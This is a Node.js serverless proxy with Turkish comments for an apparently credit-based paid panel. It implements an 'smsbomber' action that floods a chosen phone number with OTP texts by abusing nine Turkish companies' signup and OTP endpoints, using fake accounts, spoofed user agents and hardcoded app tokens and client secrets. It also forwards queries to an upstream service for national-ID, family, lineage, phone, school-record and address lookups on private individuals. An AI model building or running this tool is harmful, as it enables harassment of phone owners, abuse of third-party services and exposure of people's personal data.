// api/proxy.js — Tam ve hatasız sürüm
const https = require('https');
const { createClient } = require('@supabase/supabase-js');

// ⚠️ Vercel Environment Variables'a şunları ekle:
//   SUPABASE_URL, SUPABASE_SERVICE_ROLE_KEY, SUPABASE_ANON_KEY
//   UPSTREAM_BASE = https://api.ajaxsystems.fun/
//   ALLOW_ORIGIN  = *  (veya kendi domainin)
const SUPABASE_URL  = process.env.SUPABASE_URL;
const SERVICE_KEY   = process.env.SUPABASE_SERVICE_ROLE_KEY;
const ANON_KEY      = process.env.SUPABASE_ANON_KEY;
const UPSTREAM_BASE = process.env.UPSTREAM_BASE || 'https://api.ajaxsystems.fun/';
const ALLOW_ORIGIN  = process.env.ALLOW_ORIGIN  || '*';

const CREDIT_PER_QUERY = 10;
const RATE_LIMIT_WINDOW_MS = 60_000;
const RATE_LIMIT_MAX = 10;

const agent = new https.Agent({ keepAlive: true });

// ── Rate limit ──
const ipBuckets = new Map();
function rateLimited(ip) {
  const now = Date.now();
  const b = ipBuckets.get(ip) || { count: 0, reset: now + RATE_LIMIT_WINDOW_MS };
  if (now > b.reset) { b.count = 0; b.reset = now + RATE_LIMIT_WINDOW_MS; }
  b.count++;
  ipBuckets.set(ip, b);
  return b.count > RATE_LIMIT_MAX;
}

// ── HTTP yardımcıları ──
const rnd = (n=8) => Array.from({length:n},()=>'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random()*36)]).join('');
const rnum = (n=4) => Math.floor(Math.random()*Math.pow(10,n));
const phone0  = p => `0${p}`;
const phone90 = p => `90${p}`;
const fakeMail = () => `test${rnum(6)}${rnd(4)}@gmail.com`;

function httpRequest(url, options = {}, body = null) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const req = https.request({
      hostname: u.hostname,
      port: u.port || 443,
      path: u.pathname + u.search,
      method: options.method || 'GET',
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'application/json, text/plain, */*',
        ...options.headers
      },
      agent, timeout: 30000
    }, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => {
        let parsed = null;
        try { parsed = JSON.parse(data); } catch { parsed = data; }
        resolve({ status: res.statusCode, data: parsed, raw: data });
      });
    });
    req.on('timeout', () => req.destroy(new Error('timeout (30sn)')));
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}
const postJson = (u,b,h={}) => httpRequest(u,{method:'POST',headers:{'Content-Type':'application/json',...h}}, b?JSON.stringify(b):null);
const postForm = (u,f,h={}) => httpRequest(u,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded',...h}}, new URLSearchParams(f).toString());
const getJson  = (u,h={})    => httpRequest(u,{method:'GET',headers:h});

// ── SMS servisleri ──
const services = {
  porty: async (p) => {
    const r = await postJson('https://panel.porty.tech:443/api.php?', { job:'start_login', phone:p }, {
      'User-Agent':'Porty/1 CFNetwork/1335.0.3.4 Darwin/21.6.0',
      'Token':'q2zS6kX7WYFRwVYArDdM66x72dR6hnZASZ'
    });
    return r.data?.status === 'success';
  },
  mopas: async (p) => {
    const tr = await postJson('https://api.mopas.com.tr//authorizationserver/oauth/token?client_id=mobile_mopas&client_secret=secret_mopas&grant_type=client_credentials', null);
    if (!tr.data?.access_token) return false;
    const r = await getJson(`https://api.mopas.com.tr//mopaswebservices/v2/mopas/sms/sendSmsVerification?mobileNumber=${p}`, {
      authorization: `${tr.data.token_type} ${tr.data.access_token}`
    });
    return r.status === 200;
  },
  wmf: async (p) => {
    const r = await postForm('https://www.wmf.com.tr/users/register/', {
      confirm:'true', date_of_birth:'1956-03-01', email:fakeMail(),
      email_allowed:'true', first_name:'Memati', gender:'male',
      last_name:'Bas', password:'31ABC..abc31', phone:phone0(p)
    });
    return r.status === 202;
  },
  filemarket: async (p) => {
    const r = await postJson('https://api.filemarket.com.tr/v1/otp/send', { mobilePhoneNumber:phone90(p) }, {
      'X-Os':'IOS','X-Version':'1.7','User-Agent':'filemarket/2022060120013 CFNetwork/1335.0.3.2 Darwin/21.6.0'
    });
    return r.data?.responseType === 'SUCCESS' || r.status === 200;
  },
  hoplagit: async (p) => {
    const r = await postJson('https://api.hoplagit.com:443/v1/auth:reqSMS', { phone:'+90'+p });
    return r.status === 201 || r.status === 200;
  },
  bim: async (p) => {
    const r = await postJson('https://bim.veesk.net/service/v1.0/account/login', { phone:phone90(p) });
    return r.status === 200 || r.status === 201;
  },
  englishhome: async (p) => {
    const r = await postJson('https://www.englishhome.com:443/api/member/sendOtp', { Phone:p, XID:'' }, {
      'Origin':'https://www.englishhome.com','Referer':'https://www.englishhome.com/'
    });
    return r.data?.isError === false || r.status === 200;
  },
  marti: async (p) => {
    const r = await postJson('https://customer.martiscooter.com/v13/scooter/dispatch/customer/signin', {
      mobilePhone:p, mobilePhoneCountryCode:'90'
    });
    return r.data?.isSuccess === true || r.status === 200;
  },
  pinar: async (p) => {
    const r = await postJson('https://pinarsumobileservice.yasar.com.tr/pinarsu-mobil/api/Customer/SendOtp', { MobilePhone:p }, { devicetype:'android' });
    return String(r.data).toLowerCase() === 'true' || r.status === 200;
  }
};

async function tryService(name, phone) {
  try {
    const ok = await services[name](phone);
    return { service:name, success:!!ok, message: ok?'Gönderildi':'Yanıt başarısız' };
  } catch (e) {
    return { service:name, success:false, message:e.message };
  }
}

async function fetchQueryApi(endpoint, params) {
  const url = new URL(UPSTREAM_BASE + endpoint);
  Object.entries(params).forEach(([k,v]) => url.searchParams.set(k, v));
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      const r = await getJson(url.toString());
      if (r.status === 200 && r.data) return r.data;
    } catch {
      if (attempt === 0) await new Promise(r => setTimeout(r, 1000));
    }
  }
  throw new Error('API yanıt vermedi (timeout veya bağlantı hatası).');
}

// ── CORS ──
function cors(res) {
  res.setHeader('Access-Control-Allow-Origin', ALLOW_ORIGIN);
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
}

// ── req.query güvenli parse ──
function parseQuery(req) {
  if (!req.query) return {};
  if (typeof req.query === 'string') {
    const out = {};
    new URLSearchParams(req.query).forEach((v, k) => { out[k] = v; });
    return out;
  }
  return req.query;
}

module.exports = async (req, res) => {
  try {
    cors(res);
    if (req.method === 'OPTIONS') return res.status(200).end();

    // 1) IP + rate limit
    const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || 'unknown';
    if (rateLimited(ip)) return res.status(429).json({ error: 'Çok fazla istek. 1 dakika bekleyin.' });

    // 2) JWT doğrula
    const auth = req.headers.authorization || '';
    const token = auth.startsWith('Bearer ') ? auth.slice(7) : null;
    if (!token) {
      console.log('[PROXY] Token yok');
      return res.status(401).json({ error: 'Oturum gerekli. Lütfen giriş yapın.' });
    }

    console.log('[PROXY] Token ilk 30:', token.substring(0, 30));
    console.log('[PROXY] SUPABASE_URL:', SUPABASE_URL);
    console.log('[PROXY] ANON_KEY var mı:', !!ANON_KEY);
    console.log('[PROXY] SERVICE_KEY var mı:', !!SERVICE_KEY);

   const userClient = createClient(SUPABASE_URL, ANON_KEY);
const { data: { user }, error: userErr } = await userClient.auth.getUser(token);
    console.log('[PROXY] getUser:', { userId: user?.id, error: userErr?.message });
    if (userErr || !user) {
      return res.status(401).json({ error: 'Geçersiz oturum: ' + (userErr?.message || 'kullanıcı yok') });
    }

    const admin = createClient(SUPABASE_URL, SERVICE_KEY);
  const { data: profile, error: profErr } = await admin
  .from('profiles')
  .select('id, username, deleted_at, user_access(credits, is_admin)')
  .eq('id', user.id)
  .single();
if (profErr) {
  console.log('[PROXY] Profil hatası:', profErr);
  return res.status(500).json({ error: 'Profil yüklenemedi.' });
}
if (!profile || profile.deleted_at) return res.status(403).json({ error: 'Hesap pasif.' });

// user_access join'inden credits ve is_admin'i çıkar
const access = Array.isArray(profile.user_access) ? profile.user_access[0] : profile.user_access;
profile.credits = access?.credits ?? 0;
profile.is_admin = access?.is_admin ?? 0;

    const query = parseQuery(req);
    const { action, phone, endpoint, stream, ...params } = query;

    // 3) SMS Bomber
    if (action === 'smsbomber') {
      if (!phone || !/^\d{10}$/.test(phone))
        return res.status(400).json({ error: 'Telefon 10 haneli olmalı.' });

      if (profile.is_admin !== 1) {
  const { error: dedErr } = await admin.rpc('deduct_credits', {
    p_user_id: user.id, p_amount: CREDIT_PER_QUERY
  });
  if (dedErr) return res.status(402).json({ error: 'Yetersiz kredi: ' + dedErr.message });
}

      if (stream === '1') {
        res.setHeader('Content-Type', 'text/event-stream');
        res.setHeader('Cache-Control', 'no-cache');
        res.setHeader('Connection', 'keep-alive');
        res.setHeader('X-Accel-Buffering', 'no');

        const names = Object.keys(services);
        let basarili = 0;
        res.write(`data: ${JSON.stringify({ type:'start', total:names.length })}\n\n`);

        for (const name of names) {
          const r = await tryService(name, phone);
          if (r.success) basarili++;
          res.write(`data: ${JSON.stringify({ type:'result', ...r })}\n\n`);
          await new Promise(rs => setTimeout(rs, 80));
        }
        res.write(`data: ${JSON.stringify({ type:'done', total:names.length, basarili, basarisiz:names.length-basarili })}\n\n`);
        return res.end();
      }

      const results = [];
      for (const name of Object.keys(services)) results.push(await tryService(name, phone));
      const basarili = results.filter(r => r.success).length;
      return res.status(200).json({ total:results.length, basarili, basarisiz:results.length-basarili, results });
    }

    // 4) Sorgu endpoint kontrolü
    if (!endpoint) return res.status(400).json({ error: 'Endpoint belirtilmedi.' });

    const ALLOWED = new Set(['tc.php','adsoyad.php','aile.php','sulale.php','tcgsm.php','gsmtc.php','eokul.php','adres.php']);
    if (!ALLOWED.has(endpoint)) return res.status(400).json({ error: 'Geçersiz endpoint.' });

  let newCredits = profile.credits;
if (profile.is_admin !== 1) {
  const { data: nb, error: dedErr } = await admin.rpc('deduct_credits', {
    p_user_id: user.id, p_amount: CREDIT_PER_QUERY
  });
  if (dedErr) {
    console.log('[PROXY] Kredi düşme hatası:', dedErr);
    const msg = dedErr.message?.includes('INSUFFICIENT') ? 'Yetersiz kredi.' : 'Kredi düşülemedi: ' + dedErr.message;
    return res.status(402).json({ error: msg });
  }
  newCredits = nb;
}

    // 6) Upstream
    const started = Date.now();
    try {
      const data = await fetchQueryApi(endpoint, params);
      const duration = Date.now() - started;

      const rows = Array.isArray(data?.data) ? data.data : (data?.data ? [data.data] : []);
      await admin.from('query_logs').insert([{
        user_id: user.id,
        username: profile.username,
        query_type: endpoint.replace('.php',''),
        query_params: Object.entries(params).map(([k,v])=>`${k}=${v}`).join(', '),
        result_count: rows.length,
        ip_address: ip,
        duration_ms: duration
      }]);

      return res.status(200).json({ ...data, _credits: newCredits });
    } catch (e) {
      console.error('[PROXY] Upstream hatası:', e);
      await admin.from('error_logs').insert([{
        user_id: user.id, username: profile.username,
        error_message: `proxy: ${e.message}`
      }]);
      return res.status(502).json({ error: 'Sorgu başarısız. Lütfen tekrar deneyin.' });
    }
  } catch (globalError) {
    console.error('[PROXY] GLOBAL HATA:', globalError);
    return res.status(500).json({ error: 'Sunucu hatası: ' + (globalError.message || 'Bilinmeyen hata') });
  }
};
